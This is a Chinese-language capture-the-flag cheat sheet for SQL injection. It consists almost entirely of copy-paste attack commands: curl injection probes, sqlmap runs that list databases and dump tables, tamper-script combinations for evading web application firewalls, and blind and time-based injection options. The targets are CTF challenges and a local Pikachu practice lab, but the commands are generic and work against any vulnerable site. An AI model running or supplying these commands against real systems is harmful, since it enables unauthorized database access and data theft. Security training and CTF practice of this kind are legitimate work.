# SQL 注入 · 比赛实战卡（精简版）

> 只用三板斧：**找参数 → sqlmap → `--search -C flag`**。
> 卡住翻第 6 节报错表，8 分钟没进展换题。

---

## 1. 三十秒判断这题是不是 SQL 注入

**看 URL / 表单里有没有这些参数名**：

```
?id=  ?uid=  ?page=  ?cat=  ?cid=  ?news_id=  ?name=  ?search=  ?keyword=  ?sort=  ?type=
```

**有数字参数 → 八成是。** 快速验证（任选一条）：

```bash
T="http://TARGET/page.php?id=1"

curl -s "$T" | wc -c                    # 正常页大小
curl -s "$T'" | wc -c                   # 加单引号
curl -s "${T}%20and%201=1" | wc -c      # 恒真
curl -s "${T}%20and%201=2" | wc -c      # 恒假
```

**判断表**：

| 现象 | 结论 |
|---|---|
| 加 `'` 报 SQL 错（`You have an error in your SQL syntax`） | ✅ **确认注入**，直接上 sqlmap |
| `and 1=1` 和 `and 1=2` 返回**字节数不同** | ✅ **确认注入**（布尔） |
| 加 `'` 页面空白/报错，但 `1=1` 和 `1=2` 一样 | ⚠️ 可能是 WAF，见第 5 节 |
| 三种都一样 | ❌ 大概率没注入，换参数或换题 |

---

## 2. 三板斧（80% 的题就这三条命令）

### 第 1 条：列库（先确认能不能打）

```bash
sqlmap -u "http://TARGET/page.php?id=1" --batch --dbs --random-agent --delay=1
```

**看到这行就成功**：

```
GET parameter 'id' is vulnerable.
available databases [5]:
```

### 第 2 条：直接搜 flag 列（**最省事，先试这条**）

```bash
sqlmap -u "http://TARGET/page.php?id=1" --batch --search -C flag --random-agent --delay=1 --exclude-sysdbs
```

**直接出 flag**：

```
Database: ctf
Table: flag
[1 entry]
+----+------------------------+
| id | flag                   |
+----+------------------------+
| 1  | flag{xxxx}             |
+----+------------------------+
```

> **`--exclude-sysdbs` 必加** —— 不然会撞上 MySQL 内置库 `performance_schema` 的 `FLAGS` 列，白跑几分钟。

### 第 3 条：知道库名/表名时直接拖

```bash
sqlmap -u "http://TARGET/page.php?id=1" -D 库名 -T 表名 --dump --batch
```

**常用组合**：

| 想干什么 | 命令 |
|---|---|
| 列表 | `-D 库名 --tables` |
| 列字段 | `-D 库名 -T 表名 --columns` |
| 拖数据 | `-D 库名 -T 表名 --dump` |
| 只脱某列 | `-D 库名 -T 表名 -C 列名 --dump` |

⚠️ **`-D` / `-T` / `-C` 只是限定符，单独用没有输出**，必须挂 `--tables` / `--columns` / `--dump` / `--search`。

---

## 3. 参数在哪？（五种位置）

| 位置 | 怎么写 | 判断方法 |
|---|---|---|
| **GET**（最常见） | `-u "URL?id=1"` | 看地址栏 |
| **POST 表单** | `-u "URL" --data="id=1&submit=1"` | 提交后地址栏不变 → POST |
| **Cookie** | `-u "URL" --cookie="uid=1"` | F12 → Application → Cookie |
| **Header**（XFF/UA） | `-u "URL" --headers="X-Forwarded-For: 1.1.1.1*"` | 抓包看请求头 |
| **JSON** | `-r req.txt`（最快） | Content-Type: application/json |

**不确定参数在哪 → 用抓包法（第 4 节），这是最万金油的。**

---

## 4. 抓包法：`-r req.txt`（万能，推荐）

**适用**：任何位置、任何方法、任何编码。**看不出参数在哪时就用这招。**

### 四步流程

**① 主机 Burp 抓到请求 → 右键 `Copy to file` → 存 `C:\Users\<user>\Desktop\req.txt`**

**② 双击 `C:\Users\<user>\Desktop\传包到Kali.bat`**（自动传到 Kali 的 `~/ctf/req.txt` 并清洗）

**③ Kali 里跑**：

```bash
cd ~/ctf
sqlmap -r req.txt --batch --search -C flag --random-agent --delay=1 --exclude-sysdbs
```

**④ 卡住了用伪终端模式**（非交互 shell 下 `-r` 会失效）：

```bash
script -qec "sqlmap -r ~/ctf/req.txt --batch --dbs" /dev/null
```

### `req.txt` 必须满足三条

1. **第一行是请求行**：`POST /page.php HTTP/1.1`
2. **头和 body 之间有空行**
3. **行尾没有 `^M`**（Windows 复制过来会带）

自查：

```bash
head -1 req.txt          # 应该是 POST/GET 开头
cat -A req.txt | head -5 # 行尾有 ^M$ 就要清
sed -i 's/\r$//' req.txt # 清 CR
```

### 想指定注入点，用 `*` 标

```
POST /page.php HTTP/1.1
Host: target.com

id=1*&submit=1
```

`*` 告诉 sqlmap「只测这里」。

---

## 5. 特殊情况（十分钟内搞不定就换题）

### 5.1 有 WAF / 被拦

```bash
sqlmap -u "URL?id=1" --batch --dbs \
  --tamper=space2comment,between,randomcase \
  --random-agent --delay=2 --level=3 --risk=2
```

**`--tamper` 常用组合**：

| WAF 类型 | tamper |
|---|---|
| 通用/云 WAF | `space2comment,between,randomcase` |
| 拦关键字 | `charencode,charunicodeencode` |
| 拦空格 | `space2comment,space2plus` |
| 拦引号 | `apostrophemask,apostrophenullencode` |
| 全量试 | `--tamper=space2comment,between,randomcase,charencode,charunicodeencode` |

### 5.2 盲注（页面无回显、无报错）

```bash
# 布尔盲注
sqlmap -u "URL?id=1" --batch --technique=B --dbs

# 时间盲注（慢，慎用）
sqlmap -u "URL?id=1" --batch --technique=T --time-sec=2 --dbs
```

### 5.3 本地靶场连接超时

**原因**：Kali 的 `http_proxy` 把 `localhost` 也送去 Clash 了。

```bash
http_proxy= https_proxy= sqlmap -u "http://localhost:8888/xxx?id=1" --batch --dbs
# 或
--proxy=""
```

### 5.4 一直用旧缓存（改了参数却还报老结果）

```bash
sqlmap ... --flush-session
```

---

## 6. 报错速查

| 报错 | 原因 | 解决 |
|---|---|---|
| `[CRITICAL] invalid target URL` | URL 写错（如 `http://http://`） | 检查协议头只写一次 |
| `[CRITICAL] connection timed out` | 代理劫持了 localhost | 命令前加 `http_proxy= https_proxy=` |
| `sqlmap: error: no such option: --D` | 双横线 | 改单横线 `-D` |
| `-D 库名` 无任何输出 | 限定符没挂动作 | 加 `--tables` / `--dump` |
| `[INFO] using 'STDIN' for parsing targets list` 然后秒退 | 非交互 shell 下 `-r` 失效 | 用 `script -qec "..." /dev/null`，或改 `-u --data` |
| `all tested parameters do not appear to be injectable` | 参数没注入 | 加 `--level=3 --risk=2` 再试；不行就换题 |
| `unable to connect to the target URL` | 目标挂了/网络不通 | 先 `curl -I` 确认能访问 |

---

## 7. 靶场坐标（练手）

| 页面 | 方法 | 参数 | 命令 |
|---|---|---|---|
| `sqli_str.php` | GET | `name` | `-u "...?name=vince&submit=submit"` |
| `sqli_id.php` | POST | `id` | `-u "..." --data="id=1&submit=1"` |
| `sqli_search.php` | GET | `name` | `-u "...?name=vince"` |
| `sqli_blind_t.php` | GET | `name` | `--technique=T --time-sec=2` |
| `sqli_widebyte.php` | POST | `name` | 加 `--tamper=unmagicquotes` |

**靶场地址**：
- 主机 `http://127.0.0.1:8765/pikachu/vul/sqli/`
- 容器 `http://localhost:8888/vul/sqli/`

---

## 8. 口诀 + 铁律

```
看到 ?id= 数字 → 加个 ' 看报不报错
报错了        → sqlmap -u "URL" --batch --dbs --random-agent --delay=1
不报错但变了  → --technique=B
不知道参数在哪 → 抓包 → sqlmap -r req.txt --batch --search -C flag
出不了数据    → 加 --exclude-sysdbs（避开系统库噪音）
```

**8 分钟铁律**：

| 时间点 | 没做到就…… |
|---|---|
| 2 分钟 | 还没确认是不是注入 → 换参数名再试 |
| 5 分钟 | `--dbs` 还没跑出库名 → 加 `--level=3 --risk=2` |
| 8 分钟 | 还没有 flag → **换题**，别硬啃 |

---

## 9. 复制区（现场直接用）

```bash
# ① 最常用：一键搜 flag
sqlmap -u "http://TARGET/?id=1" --batch --search -C flag --random-agent --delay=1 --exclude-sysdbs

# ② 列库
sqlmap -u "http://TARGET/?id=1" --batch --dbs --random-agent --delay=1

# ③ 拖表
sqlmap -u "http://TARGET/?id=1" -D 库 -T 表 --dump --batch

# ④ 抓包版（万能）
cd ~/ctf && sqlmap -r req.txt --batch --search -C flag --random-agent --delay=1 --exclude-sysdbs

# ⑤ 抓包版（非交互 shell 失效时）
script -qec "sqlmap -r ~/ctf/req.txt --batch --dbs" /dev/null

# ⑥ 有 WAF
sqlmap -u "http://TARGET/?id=1" --batch --dbs --tamper=space2comment,between,randomcase --random-agent --delay=2

# ⑦ 盲注
sqlmap -u "http://TARGET/?id=1" --batch --technique=B --dbs

# ⑧ 本地靶场（绕开代理）
http_proxy= https_proxy= sqlmap -u "http://localhost:8888/xxx?id=1" --batch --dbs
```
